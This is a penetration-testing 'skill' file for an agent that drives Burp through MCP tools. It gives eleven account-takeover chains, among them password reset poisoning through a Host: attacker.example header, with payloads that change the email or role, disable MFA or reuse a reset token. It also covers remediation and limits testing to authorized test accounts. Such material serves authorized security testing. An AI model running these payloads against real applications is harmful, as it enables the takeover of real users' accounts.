---
skill: account-takeover-through-logic-flaws
name: Account Takeover Through Logic Flaws
version: 1.0.0
category: logic
severity: critical
owasp: [A04:2021, A07:2021]
cwe: [CWE-840, CWE-287, CWE-620]
tags: [vapt, logic, ato, takeover, chain]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents]
inputs: [target, endpoints, test_user]
outputs: [findings.json, poc/, evidence/]
---
# Account Takeover Through Logic Flaws

## Purpose
Detect account-takeover chains enabled by business logic flaws —
email change without verification, password reset poisoning, MFA
bypass via workflow, invite-code abuse, IDOR on account update.

> **Chain skill** — combines multiple findings into ATO. Most
> building blocks live in `99` (business logic), `26`/`27` (reset),
> `25` (MFA bypass), `53`/`57` (authz).

## Cross-refs
- **`99-business-logic-vulnerabilities`** — **primary**
- **`25-mfa-bypass`** · **`26-weak-password-reset`** · **`27-password-reset-token-leakage`**
- **`32-authentication-logic-flaws`** · **`57-parameter-based-authorization-bypass`**
- **`59-mass-assignment`** (role/email overwrite)

## When to Use
- Client asks "can I takeover an account?"
- After `99` found multiple logic flaws.
- Any "email change" / "password change" / "profile update" endpoint.

## Common ATO Chains

**Chain 1 — email change without verification**
```
1. Login as attacker.
2. POST /account/email {"email": "victim@x.com"} → 200 (accepted)
3. Trigger password reset for victim@x.com → goes to attacker's inbox
   (attacker now controls email "victim@x.com" in the app).
4. Reset victim's password → ATO.
```
Check: does email change require verification? Rate limit? Re-auth?

**Chain 2 — password reset poisoning (cross-ref `26`)**
```
1. Trigger reset for victim with Host: attacker.example → email link
   points to attacker.
2. Victim clicks → attacker receives token.
3. Reset victim's password → ATO.
```

**Chain 3 — invite yourself as admin (cross-ref `59`)**
```
1. POST /invite {"email": "attacker@x.com", "role": "admin"}
2. Accept invite → attacker is now admin.
```

**Chain 4 — IDOR on account update (cross-ref `52`)**
```
1. PUT /api/users/<victim_id> {"email": "attacker@x.com"}
   with low-priv token.
2. Email changed → reset → ATO.
```

**Chain 5 — mass assignment role change (cross-ref `59`)**
```
1. PUT /me {"role": "admin"}
2. Admin access → ATO of any user (via admin panel).
```

**Chain 6 — MFA bypass via step skip (cross-ref `25`)**
```
1. Login step 1 (password) → session.
2. Skip MFA step by direct navigation.
3. Access account → ATO without MFA.
```

**Chain 7 — password reset token reuse (cross-ref `27`)**
```
1. Trigger reset for own account, capture token T.
2. Reuse T for victim's account.
3. Reset victim password.
```

**Chain 8 — OTP brute force (cross-ref `155`)**
```
1. Trigger OTP for victim.
2. Brute force OTP (6-digit, no rate limit).
3. Login → ATO.
```

**Chain 9 — captcha bypass + weak password (cross-ref `22` + `19`)**
```
1. Bypass captcha (race or header).
2. Brute force victim password (weak policy).
3. Login → ATO.
```

**Chain 10 — session fixation (cross-ref `48`)**
```
1. Set victim's session cookie before login.
2. Victim logs in → session becomes authenticated.
3. Attacker uses same session → ATO.
```

**Chain 11 — OAuth state manipulation**
```
1. Trigger OAuth for attacker → get `state=xyz`.
2. Victim clicks OAuth link for attacker's `state`.
3. Victim's account linked to attacker's OAuth → ATO.
```
(Cross-ref OAuth skill — not in this set.)

## Workflow
1. **Enumerate account-related endpoints** via `get_proxy_history` +
   `get_sitemap`.
2. **Test each endpoint in isolation**:
   - email change → requires verification? requires password? requires
     MFA?
   - password reset → token bound to user? expires? single-use?
   - profile update → fields allowlisted? authz enforced?
   - MFA disable → requires password / MFA?
   - admin role → requires admin authz?
3. **Test chains** — combine findings:
   - Email change bypass + reset = ATO.
   - IDOR + profile = ATO.
   - Mass assign role + admin panel = ATO.
4. **Confirm** — you can take over a *second* account (test account)
   using only attacker credentials + logic chain.
5. **Report** — one finding per ATO chain, with severity critical.

## Payload Library

**Email change without verification**
```http
POST /account/email HTTP/1.1
Cookie: session=<attacker>

{"email": "victim@x.com"}
```
(If accepted immediately without sending confirmation to victim's
email → chain possible.)

**Email change without password**
```http
POST /account/email {"email": "victim@x.com"}     (no current password)
```
(If accepted → weaker.)

**Email change without MFA**
```http
POST /account/email {"email": "victim@x.com"}     (no MFA step)
```

**Role change via profile**
```http
PUT /me {"role": "admin"}
PUT /me {"is_admin": true}
PUT /me {"permissions": ["admin"]}
```

**Email change via mass assignment**
```http
PUT /me {"email": "victim@x.com", "email_verified": true}
```

**MFA disable without password**
```http
POST /account/mfa/disable {"password": ""}
POST /account/mfa/disable                                    (no body)
```

**Recovery email change**
```http
POST /account/recovery {"email": "attacker@x.com"}
```
(If recovery email is changed to attacker → can receive reset tokens.)

**Change email = change username**
```http
POST /account/username {"username": "victim"}
```
(If username becomes victim → login as victim.)

**Phone number change**
```http
POST /account/phone {"phone": "+1-attacker-number"}
```
(If phone changes without verification → reset via SMS → ATO.)

**Password change without current**
```http
POST /account/password {"new": "attacker123"}
POST /account/password {"old": "", "new": "attacker123"}
```
(If no old-password check → ATO on shared session.)

**Chain confirmation**
```
1. Login as attacker (session A).
2. POST /account/email {"email": "victim@x.com"} → 200.
3. POST /password/reset {"email": "victim@x.com"} → 200.
4. Check attacker's inbox → reset link received.
5. Use link → reset victim's password.
6. Login as victim → ATO.
```

## Detection
| Signal | Meaning |
|---|---|
| Email change without verification | Chain step |
| Password change without current | Chain step |
| MFA disable without password | Chain step |
| Role change via profile | Chain step |
| IDOR on account update | Chain step |
| Mass assignment role | Chain step |
| Reset token not bound | Chain step |
| Combined chain works | ATO confirmed |

## False Positives
- Email change sends verification to new email → safe.
- Email change requires password → safer.
- Reset link tied to old email → victim receives.
- Role check on server → safe.
- MFA enforced on sensitive actions → safer.
- Chain requires improbable victim interaction → lower severity.

## Burp MCP Hooks
- `get_proxy_history` for account endpoints.
- `send_http1_request` for chain steps.
- `set_active_editor_contents` for Repeater (save chain).
- Test with test mailbox (for reset link capture).
- `send_burp_collaborator` for OOB email/link capture.

## Reporting
Chain description, each step, endpoint, payload, proof of ATO (login
as second test account with attacker-credentials), impact (ATO),
CVSS (critical).

## Remediation
- **Email change requires verification** — send link to new email,
  require password / MFA re-auth.
- **Password change requires current password + MFA.**
- **MFA disable requires current password + MFA.**
- **Reset token**: CSPRNG, bound to user, single-use, short TTL (≤15
  min), no `Host` from request.
- **Role change** requires admin authz (cross-ref `53`).
- **Mass assignment** allowlist (cross-ref `59`).
- **IDOR** authz on object (cross-ref `52`).
- **Username change** same as email change.
- **Phone change** requires SMS verification.
- **Recovery email** same protections.
- **Session rotation** on sensitive changes.
- **Notify user** on email / password / MFA change.
- **Step-up re-auth** for sensitive operations.

## Safety & Rules
- Authorized scope only.
- **Use two test accounts** — attacker + victim — provided by client.
- **Do not** attempt ATO on real user accounts.
- **Do not** reset real user passwords.
- **Do not** change real users' email / phone.
- Stop at proof of ATO against victim test account.
- Clean up (revert email, password changes).
- Log every request.

## References
- OWASP: "Account Takeover"
- CWE-840 / CWE-287 / CWE-620
- PortSwigger: "Account takeover" research
- HackerOne: ATO writeups

## Card
```markdown
---
skill: account-takeover-through-logic-flaws
card: true
full: full/152-account-takeover-through-logic-flaws.md
severity: critical
---
# Account Takeover via Logic Flaws — Card

## Purpose
Chain multiple logic flaws → ATO. Load `99` first.

## Load when
- Client asks "can you takeover an account?"
- Multiple logic findings in `99`
- Any account-related endpoint

## Top chains
| Chain | Steps |
|---|---|
| Email change → reset | POST /email victim → reset → inbox → ATO |
| Reset poison | Host: attacker on /forgot |
| Invite self admin | POST /invite role=admin → accept |
| IDOR on update | PUT /users/victim {email: attacker} |
| Mass assign role | PUT /me {role: admin} |
| MFA bypass skip | Skip step 2 |
| Reset token reuse | Reset own → reuse token for victim |
| OTP brute | 6-digit, no rate limit |
| Session fixation | Pre-set cookie |

## Confirmed when
- Second test account taken over via chain

## MCP tools
`send_http1_request`, `get_proxy_history`,
`set_active_editor_contents`.

## Cross-refs
- **99 business logic** (primary)
- **25 MFA bypass** · **26/27 reset** · **32 auth logic**
- **52 IDOR** · **57 parameter** · **59 mass assignment**
- **48 session fixation**
```